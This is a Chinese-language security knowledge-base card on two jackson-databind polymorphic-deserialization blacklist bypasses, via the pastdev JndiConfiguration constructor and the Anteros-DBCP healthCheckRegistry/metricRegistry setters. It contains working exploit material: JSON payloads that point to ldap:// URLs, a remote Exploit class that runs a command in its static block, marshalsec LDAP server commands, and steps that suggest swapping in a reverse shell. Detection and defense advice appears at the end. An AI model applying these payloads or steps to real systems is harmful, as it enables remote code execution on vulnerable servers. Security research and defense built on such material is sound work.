---
id: web-java-deser-jackson-blacklist-bypass-jndiconfiguration-anterosdbcp
title: Jackson-databind 黑名单绕过两则：com.pastdev JndiConfiguration 构造器 lookup 与 AnterosDBCPDataSource 的 healthCheckRegistry/metricRegistry setter lookup
type: scenario
domain: web
path: web/java/deserialization/jackson
technique: jackson-blacklist-bypass-thirdparty-jndi-config-anteros
tags:
- java
- jackson
- deserialization
- polymorphic
- enabledefaulttyping
- blacklist-bypass
- jndi
- ldap
- anteros
- pastdev
cve: []
severity: critical
confidence: high
status: verified
affected_versions: jackson-databind before 2.9.10.4、before 2.8.11.6、before 2.7.9.7（原文明确）
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V986
  verified_at: '2026-11-21T02:13:48+08:00'
  notes: 已对照原文及关键源码图核对：issue 2798 新增黑名单行 com.pastdev.httpcomponents.configuration.JndiConfiguration（图05），其String构造器直接InitialContext.lookup（图06）；issue 2814 AnterosDBCPDataSource extends AnterosDBCPConfig（图12），setHealthCheckRegistry调super（图13/14），getObjectOrPerformJndiLookup对String执行initCtx.lookup（图15）；JndiConfiguration与healthCheckRegistry/metricRegistry两组PoC均弹计算器（图03/08/09）；标题为CVE-2020-xxxx当时未分配，cve留空正确；affected_versions按原文明确三区间设置；卡内核查无来源字段/原文链接/署名信息；dedup候选均为related不同入口，与fastjson同sink不同框架入口的dedup_review理由成立；未执行PoC。
url: /docs/web/java/deserialization/jackson/web-java-deser-jackson-blacklist-bypass-jndiconfiguration-anterosdbcp/
draft: false
kb_aliases:
- CVE-2020-xxxx Jackson
- JndiConfiguration JNDI 注入
- com.pastdev.httpcomponents.configuration.JndiConfiguration
- AnterosDBCPDataSource
- AnterosDBCPConfig metricRegistry
- Jackson 黑名单绕过二则
- jackson-databind 2.9.10.4 绕过
---

## 一句话结论

开启 `enableDefaultTyping()` 的 jackson-databind（2.9.10.4 / 2.8.11.6 / 2.7.9.7 之前）中，`com.pastdev.httpcomponents.configuration.JndiConfiguration` 的单 String 构造器会直接 `InitialContext.lookup()`，`br.com.anteros.dbcp.AnterosDBCPDataSource` 的 `healthCheckRegistry`/`metricRegistry` setter 也会把可控字符串交给 `lookup()`；这两个第三方类当时不在 `SubTypeValidator` 黑名单内，攻击者用多态数组 payload 即可让服务端连接恶意 LDAP/RMI（低版本 JDK）并加载远程类执行命令。

## 原理

- **Jackson 多态反序列化的能力**：`enableDefaultTyping()` 后，JSON 可以携带类型信息；数组形式 `["<类名>", <值>]` 会按类名实例化对象并把第二项绑定到它（单值构造器/属性 setter）。`SubTypeValidator` 用黑名单拒绝已知危险类，但黑名单只能枚举历史 gadget，无法覆盖新依赖里的 JNDI 工厂/构造器。
- **Gadget 1：JndiConfiguration**（对应 jackson-databind issue 2798）：
  ```java
  public class JndiConfiguration extends MapConfiguration {
      public JndiConfiguration(String jndiRoot) throws NamingException {
          this.load((Context)(new InitialContext()).lookup(jndiRoot));
      }
  }
  ```
  payload `["com.pastdev.httpcomponents.configuration.JndiConfiguration","ldap://attacker/Exploit"]` 让 Jackson 用第二项字符串调用该构造器，构造函数内 `InitialContext.lookup` 即触发 JNDI；类名在修复前的黑名单中不存在。依赖：`com.pastdev.httpcomponents:configuration:0.1.3`。
- **Gadget 2：AnterosDBCPDataSource / AnterosDBCPConfig**（对应 issue 2814）：
  ```java
  public void setHealthCheckRegistry(Object healthCheckRegistry) {   // AnterosDBCPDataSource
      super.setHealthCheckRegistry(healthCheckRegistry);
  }
  public void setHealthCheckRegistry(Object healthCheckRegistry) {   // AnterosDBCPConfig
      if (healthCheckRegistry != null) {
          healthCheckRegistry = this.getObjectOrPerformJndiLookup(healthCheckRegistry);
          ...
      }
  }
  private Object getObjectOrPerformJndiLookup(Object object) {
      if (object instanceof String) {
          InitialContext initCtx = new InitialContext();
          return initCtx.lookup((String)object);
      }
      return object;
  }
  ```
  Jackson 绑定 `healthCheckRegistry`（或父类 `metricRegistry`）属性时调用 setter，字符串值进入 `lookup`。依赖：`br.com.anteros:Anteros-DBCP:1.0.1`。
- **远程类加载的 JDK 限制**：文章用 LDAP 方式，远程 codebase 加载要求 JDK 低于 11.0.1、8u191、7u201、6u211（原文测试环境 1.8.0_181）；高版本 JDK 关闭了远程 codebase，需改用本地 gadget 或二次反序列化，文章未涉及。
- **为什么成立**：黑名单是"已知类名枚举"，第三方 jar 中任何构造器/setter 内做 JNDI lookup、且在反序列化时会被 Jackson 调用的类都可作为绕过点；`enableDefaultTyping` 把"能否实例化任意类"交给了请求输入。

## 触发条件

- jackson-databind before 2.9.10.4 / 2.8.11.6 / 2.7.9.7，且应用开启了 `enableDefaultTyping()`（或等价 default typing）。
- classpath 存在 `com.pastdev.httpcomponents:configuration:0.1.3` 或 `br.com.anteros:Anteros-DBCP:1.0.1`。
- 攻击者可控传给 `ObjectMapper.readValue` 的 JSON，并能搭建可被目标访问的 LDAP/RMI 服务与 HTTP 托管恶意 class。
- JDK 低于 11.0.1/8u191/7u201/6u211（远程 codebase 可用）；否则需要本地 gadget。

## 利用步骤

1. 确认目标 Jackson 版本与是否开启 default typing（响应/报错/依赖信息），确认第三方依赖存在。
2. 编写并编译 `Exploit.java`（静态块 `Runtime.getRuntime().exec("calc")`），把 `Exploit.class` 放到攻击者 HTTP 根目录。
3. 用 marshalsec 启动 LDAP 引用服务，指向 `http://attacker:8000/#Exploit`。
4. 向目标 JSON 入口提交多态 payload（见 PoC）；Jackson 实例化第三方类并触发 `lookup`。
5. 目标 LDAP 回连并加载远程 `Exploit.class`，静态块执行命令；替换命令为反弹 shell/落地载荷。
6. Anteros 变体可换 `healthCheckRegistry` 或 `metricRegistry` 属性，二者最终都到同一个 lookup sink。

## PoC

```java
// 触发端
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
String p1 = "[\"com.pastdev.httpcomponents.configuration.JndiConfiguration\",\"ldap://127.0.0.1:1099/Exploit\"]";
mapper.readValue(p1, Object.class);
```

```text
// Anteros 变体 1 / 2
["br.com.anteros.dbcp.AnterosDBCPDataSource",{"healthCheckRegistry":"ldap://127.0.0.1:1099/Exploit"}]
["br.com.anteros.dbcp.AnterosDBCPDataSource",{"metricRegistry":"ldap://127.0.0.1:1099/Exploit"}]
```

```java
// 远程类
public class Exploit {
    static {
        try { Runtime.getRuntime().exec("calc"); } catch (Exception e) { e.printStackTrace(); }
    }
}
```

```bash
# 托管 class 与 LDAP 引用服务（marshalsec），示意
python3 -m http.server 8000            # 放置 Exploit.class
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://127.0.0.1:8000/#Exploit" 1099
```

## 变体与关联

- 变体：Anteros 的 `metricRegistry` 走父类 `setMetricRegistry`，与 `healthCheckRegistry` 同 sink；换属性名即可，PoC 均验证弹计算器。
- 变体：黑名单绕过思路可套用到任何第三方类中"构造器/setter 调用 `InitialContext.lookup`/`getObjectOrPerformJndiLookup`"的实现，审计时全局搜索 `lookup(` 的 setter。
- 关联：[[web-java-deser-fastjson-thirdparty-jndi-factory-blacklist-gap]]（同一 AnterosDBCPConfig.metricRegistry sink 在 fastjson <=1.2.66 下的利用；本文是 Jackson default typing 入口，payload 与触发方式不同）。
- 关联：[[web-java-deserialization-jackson-thirdparty-jdbcrowsetimpl-jndi-blacklist-bypass]]（同为 Jackson 第三方 JNDI gadget 绕过）。
- 关联：[[web-java-deser-jackson-cve-2020-36186-tomcat-dbcp-peruserpooldatasource-jndi]]、[[web-java-deser-jackson-logback-jndiconnectionsource-lookup]]（同框架其他 JNDI sink）。
- 影响边界：需开启 default typing 且有对应第三方 jar；高版本 JDK 的远程 codebase 限制会使 LDAP 加载失败，需要改为本地 gadget；升级 Jackson/黑名单可封堵。

## 检测与防御

- 检测：JSON 请求中出现 `com.pastdev.httpcomponents.configuration.JndiConfiguration`、`br.com.anteros.dbcp.AnterosDBCPDataSource`/`AnterosDBCPConfig`、`healthCheckRegistry`/`metricRegistry` 指向 `ldap://`/`rmi://`；JVM 出站 LDAP/RMI 连接。
- 检测：依赖树中出现 pastdev configuration、Anteros-DBCP 等非常用库，结合 Jackson default typing 使用情况评估。
- 防御：升级 jackson-databind 至修复版本（2.9.10.4/2.8.11.6/2.7.9.7 及以上）；禁止 `enableDefaultTyping`，改用 `activateDefaultTyping` 配合白名单 `PolymorphicTypeValidator`。
- 防御：移除不需要的第三方 jar，缩小 classpath；升级 JDK 关闭远程 codebase；限制 JVM 出站 LDAP/RMI/DNS。
